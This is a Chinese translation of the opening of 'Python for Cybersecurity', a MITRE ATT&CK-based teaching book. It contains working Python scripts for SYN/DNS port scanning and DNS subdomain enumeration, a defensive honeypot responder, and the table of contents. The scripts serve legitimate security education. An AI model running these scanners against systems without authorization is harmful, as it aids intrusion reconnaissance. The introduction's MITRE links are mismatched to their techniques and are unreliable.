

# 面向网络安全的PYTHON®

利用PYTHON进行网络攻击与防御

Howard E. Poston III

WILEY

## 目录

- [封面](Cover)
- [书名页](Title Page)
- [引言](Introduction)
    - [本书结构](How This Book Is Organized)
    - [所需工具](Tools You Will Need)
    - [从这里开始](From Here)
- [第1章：实现Pre-ATT&CK目标](CHAPTER 1: Fulfilling Pre-ATT&CK Objectives)
    - [主动扫描](Active Scanning)
    - [搜索开放技术数据库](Search Open Technical Databases)
    - [总结](Summary)
    - [建议练习](Suggested Exercises)
- [第2章：获取初始访问权限](CHAPTER 2: Gaining Initial Access)
    - [有效账户](Valid Accounts)
    - [通过可移动介质复制](Replication Through Removable Media)
    - [总结](Summary)
    - [建议练习](Suggested Exercises)
- [第3章：实现代码执行](CHAPTER 3: Achieving Code Execution)
    - [Windows管理规范](Windows Management Instrumentation)
    - [计划任务/作业](Scheduled Task/Job)
    - [总结](Summary)
    - [建议练习](Suggested Exercises)
- [第4章：维持持久化](CHAPTER 4: Maintaining Persistence)
    - [启动或登录自动启动执行](Boot or Logon Autostart Execution)
    - [劫持执行流](Hijack Execution Flow)
    - [总结](Summary)
    - [建议练习](Suggested Exercises)
- [第5章：执行权限提升](CHAPTER 5: Performing Privilege Escalation)
    - [启动或登录初始化脚本](Boot or Logon Initialization Scripts)
    - [劫持执行流](Hijack Execution Flow)
    - [总结](Summary)
    - [建议练习](Suggested Exercises)
- [第6章：规避防御](CHAPTER 6: Evading Defenses)
    - [削弱防御](Impair Defenses)
    - [隐藏痕迹](Hide Artifacts)
    - [总结](Summary)
    - [建议练习](Suggested Exercises)
- [第7章：访问凭据](CHAPTER 7: Accessing Credentials)
    - [从密码存储中获取凭据](Credentials from Password Stores)
    - [网络嗅探](Network Sniffing)
    - [总结](Summary)
    - [建议练习](Suggested Exercises)
- [第8章：执行发现](CHAPTER 8: Performing Discovery)
    - [账户发现](Account Discovery)
    - [文件和目录发现](File and Directory Discovery)
    - [总结](Summary)
    - [建议练习](Suggested Exercises)
- [第9章：横向移动](CHAPTER 9: Moving Laterally)
    - [远程服务](Remote Services)
    - [使用替代认证材料](Use Alternative Authentication Material)
    - [总结](Summary)
    - [建议练习](Suggested Exercises)
- [第10章：收集情报](CHAPTER 10: Collecting Intelligence)
    - [剪贴板数据](Clipboard Data)
    - [电子邮件收集](Email Collection)
    - [总结](Summary)
    - [建议练习](Suggested Exercises)
- [第11章：实施命令与控制](CHAPTER 11: Implementing Command and Control)
    - [加密通道](Encrypted Channel)
    - [协议隧道](Protocol Tunneling)
    - [总结](Summary)
    - [建议练习](Suggested Exercises)
- [第12章：数据渗出](CHAPTER 12: Exfiltrating Data)
    - [替代协议](Alternative Protocols)
    - [非应用层协议](Non-Application Layer Protocols)
    - [总结](Summary)
    - [建议练习](Suggested Exercises)
- [第13章：造成影响](CHAPTER 13: Achieving Impact)
    - [为影响而加密数据](Data Encrypted for Impact)
    - [移除账户访问权限](Account Access Removal)
    - [总结](Summary)
    - [建议练习](Suggested Exercises)
- [索引](Index)
- [版权](Copyright)
- [献词](Dedication)
- [关于作者](About the Author)
    - [致谢](Acknowledgments)
- [关于技术编辑](About the Technical Editor)
- [最终用户许可协议](End User License Agreement)

## 表格列表

- 第1章
    - 表1.1：DNSExplorer默认主机
- 第2章
    - 表2.1：Windows登录类型
- 第6章
    - 表6.1：Windows服务启动代码

## 插图列表

# 第1章

- [图1.1：MITRE Pre-ATT&CK](Figure 1.1: MITRE Pre-ATT&CK)
- [图1.2：Wireshark中的SYN扫描](Figure 1.2: SYN scan in Wireshark)

### 第2章

- [图2.1：MITRE ATT&CK：初始访问](Figure 2.1: MITRE ATT&CK: Initial Access)
- [图2.2：Telnet认证示例](Figure 2.2: Sample Telnet authentication)
- [图2.3：Windows事件日志示例](Figure 2.3: Sample Windows Event log)
- [图2.4：登录失败尝试](Figure 2.4: Failed login attempt)
- [图2.5：USB目录](Figure 2.5: USB directory)

### 第3章

- [图3.1：MITRE ATT&CK：执行](Figure 3.1: MITRE ATT&CK: Execution)
- [图3.2：WMI事件日志条目示例](Figure 3.2: Sample WMI Event log entry)
- [图3.3：WMI日志条目XML](Figure 3.3: WMI log entry XML)

### 第4章

- [图4.1：MITRE ATT&CK：持久化](Figure 4.1: MITRE ATT&CK: Persistence)
- [图4.2：Windows注册表](Figure 4.2: Windows Registry)
- [图4.3：自动运行键示例](Figure 4.3: Example Autorun keys)
- [图4.4：HKEY_USERS注册表配置单元](Figure 4.4: HKEY_USERS Registry hive)
- [图4.5：已编辑的自动运行键](Figure 4.5: Edited Autorun key)
- [图4.6：已修改的路径值](Figure 4.6: Modified path value)
- [图4.7：本地安全策略对话框](Figure 4.7: Local Security Policy dialog)
- [图4.8：权限对话框](Figure 4.8: Permissions dialog)
- [图4.9：高级安全设置对话框](Figure 4.9: Advanced Security Setting dialog)
- [图4.10：已编辑的注册表值事件](Figure 4.10: Edited Registry value event)

### 第5章

- [图5.1：MITRE ATT&CK：权限提升](Figure 5.1: MITRE ATT&CK: Privilege Escalation)

### 第6章

- [图6.1：MITRE ATT&CK：防御规避](Figure 6.1: MITRE ATT&CK: Defense Evasion)
- [图6.2：Malwarebytes服务注册表键](Figure 6.2: Malwarebytes service Registry key)

### 第7章

- [图7.1：MITRE ATT&CK：凭据访问](Figure 7.1: MITRE ATT&CK: Credential Access)
- [图7.2：本地状态属性对话框](Figure 7.2: Local State Properties dialog)
- [图7.3：高级安全设置对话框](Figure 7.3: Advanced Security Settings dialog)
- [图7.4：文件审核条目示例](Figure 7.4: Sample file auditing entry)
- [图7.5：审核事件示例](Figure 7.5: Sample auditing event)
- [图7.6：Wireshark中的FTP数据包示例](Figure 7.6: Sample FTP packet in Wireshark)
- [图7.7：Wireshark中的SMTP会话示例](Figure 7.7: Sample SMTP conversation in Wireshark)
- [图7.8：Wireshark中的Telnet会话示例](Figure 7.8: Sample Telnet conversation in Wireshark)
- [图7.9：使用伪造凭据的FTP连接](Figure 7.9: FTP connection with fake credentials)

### 第8章

- [图8.1：MITRE ATT&CK：发现](Figure 8.1: MITRE ATT&CK: Discovery)
- [图8.2：特殊登录事件示例](Figure 8.2: Sample special logon event)

### 第9章

- [图9.1：MITRE ATT&CK：横向移动](Figure 9.1: MITRE ATT&CK: Lateral Movement)
- [图9.2：Wireshark中的SMB文件创建](Figure 9.2: SMB file create in Wireshark)
- [图9.3：Wireshark中的SMB认证](Figure 9.3: SMB authentication in Wireshark)

# 第10章

- [图10.1：MITRE ATT&CK：收集](Figure 10.1: MITRE ATT&CK: Collection)

### 第11章

- [图11.1：MITRE ATT&CK：命令与控制](Figure 11.1: MITRE ATT&CK: Command and Control)
- [图11.2：加密通道示例](Figure 11.2: Sample encrypted channel)
- [图11.3：协议隧道示例](Figure 11.3: Sample protocol tunneling)

# 第12章

- [图12.1：MITRE ATT&CK：数据渗出](Figure 12.1: MITRE ATT&CK: Exfiltration)
- [图12.2：替代协议示例](Figure 12.2: Sample alternative protocol)
- [图12.3：非应用层协议示例](Figure 12.3: Sample non-application layer protocol)

# 第13章

- [图13.1：MITRE ATT&CK：影响](Figure 13.1: MITRE ATT&CK: Impact)
- [图13.2：数据加密示例](Figure 13.2: Sample data encryption)
- [图13.3：账户访问移除示例](Figure 13.3: Sample account access removal)

网络流量，使用`scapy`比从头开始尝试要容易得多。

## 本书的组织结构

本书基于MITRE ATT&CK框架组织。MITRE ATT&CK框架是MITRE公司开发的一个工具，旨在帮助理解网络攻击的工作原理。它将网络攻击的生命周期分解为攻击者在实现最终目标过程中可能需要达成的各个目标。对于这些目标中的每一个，MITRE ATT&CK都描述了多种实现方式。

## 战术与技术

MITRE ATT&CK框架以层级结构组织。该层级的顶层是MITRE *战术*，描述了攻击者在网络攻击期间可能希望达成的目标。这些战术包括以下内容：

- 侦察
- 资源开发
- 初始访问
- 执行
- 持久化
- 权限提升
- 防御规避
- 凭证访问
- 发现
- 横向移动
- 收集
- 命令与控制
- 数据渗出
- 影响

对于这些战术中的每一个，MITRE ATT&CK都概述了几种技术和子技术，描述了实现这些目标的具体方法。例如，攻击者可以使用暴力破解（https://attack.mitre.org/tactics/TA0006/）或网络嗅探（https://attack.mitre.org/techniques/T1110/）来实现凭证访问（https://attack.mitre.org/techniques/T1040/）。每种技术和子技术都有自己的页面，描述攻击如何执行、如何检测等。

本书围绕MITRE ATT&CK框架构建。每个战术将有自己的章节（前两个战术除外，它们被合并到MITRE Pre-ATT&CK中）。

每个章节将探讨其战术中的两种技术以及如何在Python中实现它们。每个攻击性部分都将与一个防御性部分配对，展示Python如何也能用于击败这些攻击向量。

## 为什么选择MITRE ATT&CK？

本书的目标是展示如何使用Python来应对网络安全用例。为此，拥有一个清晰的框架来概述不同的攻击性和防御性网络安全任务非常有帮助。

MITRE ATT&CK通过其战术和技术的层级结构提供了这个框架，该结构描述了网络攻击的各种目标以及如何实现它们。本书从MITRE ATT&CK的每个战术中提取攻击技术，并展示如何使用Python实现这些技术以及防御性对策。

除了这种结构之外，MITRE ATT&CK也很有用，因为它提供了丰富的额外资源和扩展空间。每种技术都包含关于攻击如何工作以及如何防御的深入信息。MITRE ATT&CK还描述了本书未涵盖的数百种技术，为将Python应用于新的用例提供了众多机会。

## 您将需要的工具

本书旨在展示如何使用Python解决各种用例。如果您没有打开Python并运行代码，那么您就做错了。

## 设置Python

本书附带的代码示例是为Python 3.9版本编写的。如果您使用的是早期版本的Python，或者如果您在阅读本书时Python已经发展到破坏向后兼容性的程度，那么这些代码示例可能对您不起作用。

要下载最新版本的Python，我们建议访问[https://www.python.org/downloads/](https://www.python.org/downloads/)。从那里，您可以下载并安装适合您系统的版本。同时，安装`pip`，并通过移除Python 2.X、安装像`python-is-python3`这样的包，或者为`python`和`pip`命令创建别名，确保Python 3是系统上的默认Python。

本书中包含的大多数示例代码都可以在Windows或*nix系统上运行。但是，某些示例确实包含特定于平台的功能，例如访问Windows日志文件。在这些情况下，如果您没有拥有必要操作系统的计算机，我们建议使用虚拟机，例如VirtualBox（[https://www.virtualbox.org/wiki/Downloads](https://www.virtualbox.org/wiki/Downloads)）或VMware Workstation（[https://www.vmware.com/products/workstation-player.html](https://www.vmware.com/products/workstation-player.html)）。

## 访问代码示例

本书的每一章将包含至少四个Python代码文件。根据练习的不同，可能还会包含额外的代码或文件。

这些代码示例可在[https://www.wiley.com/go/pythonforcybersecurity](https://www.wiley.com/go/pythonforcybersecurity)的“下载代码”标签页上获取。代码示例以标有章节号的ZIP文件形式提供。在开始一章之前，请下载相应的文件并解压其内容。

这些代码示例可能会随着时间的推移而更新，以保持与当前Python版本、库和操作系统内部结构（例如Windows如何组织其注册表和事件日志）的兼容性。如果发生这种情况，可下载的代码示例可能与文本中的示例代码不完全匹配。

## 安装包

Python在网络安全方面的主要优势之一是它提供了广泛的库。本书附带的许多代码示例都需要核心Python发行版中未包含的包。

从[https://www.wiley.com/go/pythonforcybersecurity](https://www.wiley.com/go/pythonforcybersecurity)的“下载代码”标签页，下载本章的ZIP文件。其中包含一个名为`requirements.txt`的文件，列出了本书中使用的Python库。

要安装这些包，请在保存此文件的目录中运行命令`python -m pip install -r requirements.txt`。如果命令成功完成，那么所有必需的包将被下载并安装到您的计算机上。

## 从这里开始

Python是一种流行、易于使用且功能强大的编程语言，使其成为网络安全自动化的理想选择。本书展示了如何将Python应用于MITRE ATT&CK框架中的各种攻击性和防御性网络安全用例。

本书旨在具有互动性，每章都包含代码示例。在进入下一章之前，请确保在您的计算机上安装Python和所需的Python库。

# 第1章
实现Pre-ATT&CK目标

最初，MITRE Pre-ATT&CK是MITRE ATT&CK框架中的一个独立矩阵。它详细描述了攻击者在尝试获得对目标环境的初始访问之前可能采取的各种准备步骤。

2020年10月，MITRE重组了ATT&CK框架，并将MITRE Pre-ATT&CK压缩为ATT&CK矩阵的两个*战术*。新版本将Pre-ATT&CK分为侦察和资源开发，如[图1.1](#figure_1_1)所示。

![](img/9ee6ebb7ef7c03336437471946d072b1_15_0.png)

**图1.1：** MITRE Pre-ATT&CK

在本章中，我们将重点关注MITRE Pre-ATT&CK的侦察战术。原因是，虽然资源开发可以自动化，但细节可能差异很大，并且攻击的这一阶段对防御者不可见。例如，Python可以用于实现用于网络钓鱼的域名生成算法（DGA）或自动化部署基于Web的服务，但这些仅适用于某些类型的攻击，并且可以很容易地以其他方式实现。

另一方面，侦察可以从自动化中显著受益。此外，Python包含几个有助于自动化侦察的包，例如`scapy`和各种DNS库。

MITRE Pre-ATT&CK框架包括10种侦察技术。在这里，我们将探讨使用Python进行主动扫描和搜索开放技术数据库技术。

本章的代码示例存档可在[https://www.wiley.com/go/pythonforcybersecurity](https://www.wiley.com/go/pythonforcybersecurity)的“下载代码”标签页上找到，包含以下示例代码文件：

- PortScan.py
- HoneyScan.py
- DNSExploration.py
- HoneyResolver.py

## 主动扫描

网络侦察可以通过主动或被动方式进行。主动侦察涉及与目标环境交互，而被动侦察可以涉及窃听流量或利用公开可用的信息源。

顾名思义，MITRE ATT&CK中的主动扫描技术是主动侦察的一个例子。它涉及对目标执行端口或漏洞扫描，以确定哪些IP地址是活动的、它们正在运行什么服务、可能存在哪些漏洞以及类似的情报。

## 使用scapy扫描网络

Nmap是用于端口扫描最常用的工具。它实现了几种不同类型的扫描，可用于检测操作系统和服务，并执行自定义漏洞扫描。

在本节中，我们将实现几个简单的扫描：

- **SYN扫描：** SYN扫描向一个端口发送TCP SYN数据包，并寻找SYN/ACK数据包作为响应。
- **DNS扫描：** DNS扫描测试目标系统上是否运行着DNS服务器。

为了实现这些扫描，我们将使用Python中的`scapy`库。`scapy`使得在网络上创建和发送自定义数据包以及嗅探网络流量以获取响应变得容易。

## PortScan.py

```python
from scapy.all import *
import ipaddress

ports = [25,80,53,443,445,8080,8443]

def SynScan(host):
    ans,unans = sr(
        IP(dst=host)/
        TCP(sport=33333,dport=ports,flags="S")
        ,timeout=2,verbose=0)
    print("Open ports at %s:" % host)
    for (s,r,) in ans:
        if s[TCP].dport == r[TCP].sport and r[TCP].flags=="SA":
            print(s[TCP].dport)

def DNSScan(host):
    ans,unans = sr(
        IP(dst=host)/
        UDP(dport=53)/
        DNS(rd=1,qd=DNSQR(qname="google.com"))
        ,timeout=2,verbose=0)
    if ans and ans[UDP]:
        print("DNS Server at %s"%host)

host = input("Enter IP Address: ")
try:
    ipaddress.ip_address(host)
except:
    print("Invalid address")
    exit(-1)

SynScan(host)
DNSScan(host)
```

代码文件`PortScan.py`使用`scapy`实现了一个简单的SYN和DNS扫描。如文件顶部所示，代码扫描一些常用端口以查找监听服务，包括25、80、53、443、445、8080和8443。

## 在scapy中实现SYN扫描

首先，看一下代码中的`SynScan`函数。如图1.2所示，SYN扫描发送一个SYN数据包，并寻找SYN/ACK作为响应。SYN/ACK表示端口开放，而RST/ACK或在两秒超时内没有响应则表示端口关闭。

| 序号 | 时间 | 源地址 | 目标地址 | 协议 | 长度 | 目标端口 | 信息 |
|---|---|---|---|---|---|---|---|
| 1 | 0.000000 | 192.168.1.209 | 192.168.1.209 | TCP | 48 | 445 | 46860 → 445 [SYN] Seq=0 Win=1024 Len=0 MSS=1460 |
| 2 | 0.000149 | 192.168.1.209 | 192.168.1.209 | TCP | 48 | 46860 | 445 → 46860 [SYN, ACK] Seq=0 Ack=1 Win=64240 Len=0 MSS=65495 |
| 3 | 0.000214 | 192.168.1.209 | 192.168.1.209 | TCP | 44 | 445 | 46860 → 445 [RST] Seq=1 Win=0 Len=0 |
| 4 | 0.000642 | 192.168.1.209 | 192.168.1.209 | TCP | 48 | 80 | 46860 → 80 [SYN] Seq=0 Win=1024 Len=0 MSS=1460 |
| 5 | 0.000729 | 192.168.1.209 | 192.168.1.209 | TCP | 44 | 46860 | 80 → 46860 [RST, ACK] Seq=1 Ack=1 Win=0 Len=0 |

### 图1.2：Wireshark中的SYN扫描

`scapy`将数据包分解为层，并使得轻松访问每一层的各个数据包字段成为可能。在`scapy`中实现SYN扫描需要在IP和TCP层设置值。必要的值包括以下内容：

- **目标IP地址：** 设置为目标系统的IP地址。
- **源端口：** `scapy`使用默认端口20，但最好设置一个较高的临时端口值。
- **目标端口：** `scapy`允许传递一个端口列表，并将为每个端口创建一个数据包。
- **TCP标志：** SYN扫描需要设置SYN标志。

这可以通过命令`IP(dst=host)/TCP(dport=ports, flags="S")`来完成。`scapy`中的层被指定为类，所需的值作为参数传递。数据包中未由用户指定的任何字段都由`scapy`自动设置。

构建SYN数据包后，`SynScan`函数使用`sr`函数发送它。这里，`sr`代表发送/接收，意味着它将传输SYN数据包并监视任何响应。已应答的SYN扫描数据包存储在`ans`中，而未应答的则存储在`unans`中。

`SynScan`中的`sr`函数超时时间为两秒。时间过后或连接以其他方式关闭后，它会解包`ans`的内容，以寻找指示端口开放的响应。

在`ans`中，`SynScan`查看`s`和`r`，它们分别是它发送的SYN数据包和它收到的响应。通过命令`s[TCP].dport`，代码访问它发出的SYN数据包的TCP层，并提取目标端口与收到的数据包的源端口进行比较。如果它们匹配，并且收到的数据包设置了SYN/ACK标志，则该端口被标记为开放。

## 在scapy中执行DNS扫描

在`scapy`中实现SYN扫描和DNS扫描的唯一区别在于代码发送的数据包的结构。SYN扫描在TCP层执行，而DNS查询通常通过UDP发送，并包含DNS层。

`scapy`为未使用的字段设置默认值的能力意味着在DNS请求数据包中只需要显式设置几个值：

- **目标IP地址：** 目标系统的IP地址。
- **UDP端口号：** 设置为53，这是DNS的默认端口。
- **期望递归（`rd`）：** 将此设置为1。
- **查询：** 一个包含所需域名（`qname`）的DNSQR结构。

这些都可以组合在命令中

```python
IP(sport=33333, dst=host) / UDP(dport=53) / DNS(rd=1, qd=DNSQR(qname="google.com")).
```

`DNSScan`函数也使用`scapy`的`sr`函数发送数据包并寻找响应。但是，它检查响应的代码比SYN扫描更简单。只有当系统运行DNS服务器时，查询才会收到响应。如果`ans`变量不为空，则扫描器已识别出DNS服务器。

## 运行代码

实现`SYNScan`和`DNSScan`函数后，剩下的就是`main`函数和运行代码。`PortScan.py`使用Python的input函数向用户请求IP地址，并使用`ipaddress` Python库中的`ip_address`函数测试其有效性。

如果IP地址有效，则代码调用`SYNScan`和`DNSScan`函数以产生以下输出。代码必须以管理员/root权限运行。

```
>python PortScan.py
Enter IP Address: 8.8.8.8
Open ports at 8.8.8.8:
53
443
DNS Server at 8.8.8.8
```

在前面的示例中，IP地址指向Google的DNS服务器。它运行DNS服务器（端口53）和Web服务器（端口443）是有道理的。

现在，尝试使用无效的IP地址运行代码。

```
>python PortScan.py
Enter IP Address: 8.8.8.257
Invalid address
```

此示例输出显示了如果代码接收到无效IP地址会发生什么。每个IPv4八位字节的有效范围是0-255。在这种情况下，`ip_address`函数拒绝用户的输入，并打印错误消息。

## 防御者的网络扫描

在上一节中，我们讨论了如何将Python和`scapy`用于进攻性的网络侦察。这些相同的工具也可以用于防御性地误导攻击者。

在本练习中，我们将研究如何让关闭的端口对攻击者看起来是开放的，以及让开放的端口看起来是关闭的。以下代码示例来自本章下载文件中的代码文件`HoneyScan.py`：

### HoneyScan.py

```python
from scapy.all import *

ip = "172.26.32.1"
ports = [53,80]
honeys = [8080,8443]

blocked = []

def analyzePackets(p):
    global blocked
    if p.haslayer(IP):
        response = \
            Ether(src=p[Ether].dst,dst=p[Ether].src)/\
            IP(src=p[IP].dst,dst=p[IP].src)/\
            TCP(sport=p[TCP].dport,dport=p[TCP].sport,ack=p[TCP].seq+1)
        source = p[IP].src
    else:
        response = \
            Ether(src=p[Ether].dst,dst=p[Ether].src)/\
            IPv6(src=p[IPv6].dst,dst=p[IPv6].src)/\
            TCP(sport=p[TCP].dport,dport=p[TCP].sport,ack=p[TCP].seq+1)
        source = p[IPv6].src
    if p[TCP].flags != "S":
        return
    port = p[TCP].dport
    if source in blocked:
        if port in ports:
            response[TCP].flags = "RA"
            print("Sending reset")
        elif port in honeys:
            response[TCP].flags = "SA"
        else:
            return
        sendp(response,verbose=False)
    else:
        if port not in ports:
            blocked += [source]
            if port in honeys:
                response[TCP].flags = "SA"
                sendp(response,verbose=False)

f = "dst host "+ip+" and tcp"
sniff(filter=f,prn=analyzePackets)
```

`HoneyScan`的目标是击败上一个示例中的`SYNScan`功能。其假设是，合法用户会知道当前哪些端口正在运行服务（列在`ports`中），因此任何试图连接到其他端口的人都可能是恶意的（并将被列入`blocked`）。当收到来自被阻止IP地址对有效端口的SYN数据包时，`HoneyScan`将发送一个RST数据包，表明该端口“已关闭”。代码还包括一个`honey`端口列表，它希望攻击者误以为这些端口是开放的。当收到对这些端口之一的请求时，代码将发送一个SYN/ACK数据包。这可以用来迷惑攻击者，或者将这些端口的流量转发到蜜罐，蜜罐可以发送欺骗性响应。

在某些情况下，目标系统可能发送一个响应，而`HoneyScan`发送另一个响应，这可能会产生竞争条件。解决这个问题的最佳方法是在像防火墙或入侵防御系统（IPS）这样的在线系统上运行`HoneyScan`。这允许系统丢弃目标系统为`honey`列表中列出的端口以及`blocked`列表中IP地址的`ports`列表中列出的端口生成的数据包。

## 使用scapy监控流量

为了知道何时发送欺骗性响应，代码需要能够监控网络流量。为此，它使用`scapy`的`sniff`函数。

`sniff`监控网络接口上的流量，并根据过滤器对其进行测试。`scapy`的过滤器使用伯克利数据包过滤器（BPF）语法定义。在前面的代码示例中，过滤器定义为`"dst host "+ip+" and tcp"`。这告诉代码查找具有特定目标IP地址（存储在`ip`中）且包含TCP层的流量。

`sniff`的`prn`参数告诉它如何处理任何匹配过滤器的数据包。在这种情况下，将`prn`设置为`analyzePackets`会将任何匹配的数据包传递给`analyzePackets`函数。

## 构建欺骗性响应

`HoneyScan`的目标是构建欺骗性响应以误导端口扫描器。根据扫描的目标（有效的开放端口或伪造端口），这些响应的细节可能有所不同；然而，欺骗性响应的整体结构始终相同。伪造的SYN/ACK或RST数据包仅在其TCP标志上有所不同。

在`scapy`中构建响应数据包比构建查询数据包更困难，因为需要将某些字段与客户端期望的值匹配。这包括以下内容：

- **MAC地址：** 此代码在以太网层构建数据包。响应的源MAC地址应是请求的目标MAC地址，反之亦然。
- **IP地址：** 与MAC地址类似，响应中的源和目标IP地址应互换。
- **端口：** 源端口和目标端口也应互换。
- **ACK编号：** TCP使用序列号和确认号来帮助系统跟踪它们在对话中的位置。响应中的ACK编号应比请求中的SEQ编号大一。

构建响应还因请求可能使用IPv4或IPv6而变得复杂。`scapy`的`haslayer`函数可用于测试是否存在这些层之一，并可以相应地构建响应。

```
response = \
Ether(src=p[Ether].dst,dst=p[Ether].src)/\
IP(src=p[IP].dst,dst=p[IP].src)/\
TCP(sport=p[TCP].dport,dport=p[TCP].sport,ack=p[TCP].seq+1)
```

前面的代码片段展示了构建IPv4版本响应数据包的过程。每一层从请求（命名为`p`）中提取值，并使用它们来设置响应中的相应值。

响应基本构建完成后，剩下的就是将TCP标志设置为SYN/ACK或RST/ACK。代码测试三种情况：

- 来自被阻止源到有效端口的流量，触发RST/ACK
- 到蜜罐端口的流量，触发SYN/ACK
- 到`ports`中不存在的端口的流量，将源添加到阻止列表，并且也可以触发SYN/ACK

如果需要响应，则通过设置`response[TCP].flags`的值来设置TCP标志的值。然后使用`scapy`的`sendp`函数将数据包发送到客户端，该函数在第2层发送流量。

## 运行代码

`HoneyScan`旨在击败`PortScan`的扫描功能。在特定系统上运行`PortScan`而不运行`HoneyScan`可能会产生以下结果：

```
>python PortScan.py
Enter IP Address: 192.168.1.209
Open ports at 192.168.1.209:
```

如图所示，目标系统没有运行`PortScan`正在查找的任何服务。在更新`HoneyScan`中的`ip`值后，执行`HoneyScan`并再次运行`PortScan`会产生此输出：

```
>python PortScan.py
Enter IP Address: 192.168.1.209
Open ports at 192.168.1.209:
8080
8443
```

现在，`PortScan`检测到8080和8443端口开放，这两个端口列在变量`honey`中。从这里，防御者可以实现一个蜜罐，并将任何未来到该端口的流量转发到它。

如果此示例代码能够丢弃来自目标计算机的合法数据包，它将最为有效。这是因为计算机将为关闭的端口发送RST，为开放的端口发送SYN/ACK。

`HoneyScan`的当前实现正在竞速使其数据包首先到达，从客户端的角度来看，它们成为“合法”响应。实现数据包过滤可以允许`HoneyScan`为客户端的请求提供唯一的响应。

## 搜索开放技术数据库

与上一节讨论的主动扫描技术不同，MITRE ATT&CK的搜索开放技术数据库技术是一种被动侦察形式。它利用了公共互联网上大量免费提供的有价值的情报。

网站、Web应用程序以及其他面向互联网的服务和资源都是为了被使用而设计的。虽然其中一些是为私人受众设计的，但许多都试图触及尽可能多的人（想想电子商务）。要使用这些资源，人们需要能够找到它们，这意味着它们需要以某种方式公开注册。

这些公共注册表之一是域名系统（DNS），它充当“互联网的电话簿”。DNS将域名（如[dns.google.com](http://dns.google.com)）映射到IP地址（如`8.8.8.8`）。

这很有用，因为它允许人们输入容易记住的域名来使用特定服务，并且这些域名可以转换为计算机使用的IP地址。对于希望了解更多关于其目标环境信息的黑客来说，它也很有用。

## 攻击性DNS探索

DNS可以成为有关组织系统及其用途的丰富信息来源。通常，DNS条目的命名方式暗示了特定机器的用途，例如[mail.example.com](http://mail.example.com)。分析这些条目可以深入了解组织的网络架构，而无需进行侵入性且高度可见的端口扫描。

## DNSExploration.py

```python
import dns
import dns.resolver
import socket

domains = {}
subs = "dns_search.txt"

res = dns.resolver.Resolver()
res.nameservers = ["8.8.8.8"]
res.port = 53

domain = "google.com"
nums = True

def ReverseDNS(ip):
    try:
        result = socket.gethostbyaddr(ip)
        return [result[0]]+result[1]
    except socket.herror:
        return []

def DNSRequest(domain):
    ips = []
    try:
        result = res.resolve(domain)
        if result:
            addresses = [a.to_text() for a in result]
            if domain in domains:
                domains[domain] = list(set(domains[domain]+addresses))
            else:
                domains[domain] = addresses
            for a in addresses:
                rd = ReverseDNS(a)
                for d in rd:
                    if d not in domains:
                        domains[d] = [a]
                        DNSRequest(d)
                    else:
                        domains[d] = [a]
    except (dns.resolver.NXDOMAIN, dns.exception.Timeout):
        return []
    return ips

def HostSearch(domain, dictionary,nums):
    successes = []
    for word in dictionary:
        d = word+"."+domain
```

## DNS 探索

代码文件 `DNSexploration.py` 演示了如何利用 DNS 进行侦察。通过对一个域名的常见主机进行 DNS 查询，它可以识别目标组织部分基础设施的用途。

### 搜索 DNS 记录

DNS 查询是请求 DNS 服务器提供与特定域名关联的 IP 地址。为了决定查询哪些域名，`DNSExplorer` 将一个常见主机列表（列在 `dns_search.txt` 中）与一个基础域名（示例中为 `google.com`）组合起来。表 1.1 显示了默认使用的主机列表。

**表 1.1：DNSExplorer 默认主机**

| www | secure | email |
| --- | --- | --- |
| mail | vpn | cloud |
| remote | dns | owa |
| blog | ftp | admin |
| webmail | test | cdn |
| server | portal | api |
| ns | host | exchange |
| smtp | support | mysql |
| pop | dev | wiki |
| imap | web | cpanel |
| admin | mx | |

在读取要搜索的主机列表后，`DNSExplorer` 的 `main` 函数会调用 `SubdomainSearch`。该函数遍历每个主机，并使用 `DNSRequest` 函数对每个主机执行 DNS 查询。

如果一个组织拥有多个特定类型的服务器，它们可能会对这些常见主机名称进行微小的变体。例如，一个拥有多个 DNS 服务器的组织可能会将它们命名为 ns1.example.com、ns2.example.com 等。如果 `nums` 的值为 `True`，`HostSearch` 函数可以选择性地将数字 0-10 附加到主机名后，以识别这些条目。

### 执行 DNS 查询

`DNSExplorer` 使用 `dns.resolver.Resolver` 类中的 `resolve` 函数来执行 DNS 查询。这在 `DNSRequest` 函数中通过命令 `result = res.resolve(domain)` 展示。此命令将返回与该子域名关联的 IP 地址集合，如果该子域名的记录不存在，则返回 `None`。

DNS 查询的结果存储在一个字典中，该字典存储了一组键值对。这个名为 `domains` 的字典将特定主机（键）映射到与其关联的 IP 地址（值）。完成后，会对发现的每个 IP 地址调用 `ReverseDNS` 函数，以查找哪些其他域名与之关联。

### 反向 DNS 查询

正向 DNS 查询将域名转换为 IP 地址，而反向 DNS 查询则从 IP 地址转换到与之关联的域名。要执行反向 DNS 查询，`ReverseDNS` 函数使用 Python `socket` 库中的 `gethostbyaddr` 函数。

此函数返回 IP 地址的主机名以及与该地址关联的别名列表（即替代主机名）。`ReverseDNS` 函数将这些结果组合成一个与请求的 IP 地址关联的域名列表。

在 `ReverseDNS` 返回到 `DNSRequest` 后，新的域名及其关联的 IP 地址被添加到 `domains` 字典中。其中一些域名是已知的（因为我们从一个域名开始）。其他域名可能是新发现的，因为一台计算机可以具有多种功能并与多个域名关联。如果反向 DNS 查询发现了新的域名，那么 `DNSRequest` 函数会使用新域名递归调用自身。

## 运行代码

`DNSExploration` 可以在没有参数的情况下运行。这样做会产生以下示例输出（已截断）：

```
>python DNSExploration.py
www.google.com: ['172.217.13.68']
iad23s60-in-f4.1e100.net: ['172.217.13.68']
mail.google.com: ['142.251.33.197']
iad23s96-in-f5.1e100.net: ['142.251.33.197']
blog.google.com: ['172.217.7.233']
iad23s58-in-f9.1e100.net: ['172.217.7.233']
ns.google.com: ['216.239.32.10']
ns1.google.com: ['216.239.32.10']
smtp.google.com: ['209.85.232.26', '209.85.232.27',
'209.85.201.26',
'209.85.201.27', '209.85.144.26']
...
```

在示例输出中，我们看到 `DNSExploration` 成功识别了几个活跃的 Google 主机名，包括 `www`、`mail`、`blog`、`ns` 和 `smtp`。对主机名潜在变体的枚举也在 ns1.google.com 中找到了匹配项。

结果还包含来自名为 1e100.net 的域名的多个不同命中，展示了代码发现独特、相关域名的能力。Google 使用此域名为其所有服务器分配域名，并在多个服务（搜索、Gmail 等）中保持一致性。该域名的由来是因为 1e100 等于一个 googol（古戈尔），这也是公司名称的来源。

### 防御者的 DNS 探索

在上一节中，我们探讨了攻击者如何利用组织的 DNS 基础设施进行侦察。公开可见的 DNS 条目为不同计算机的功能及其托管的服务提供了线索。

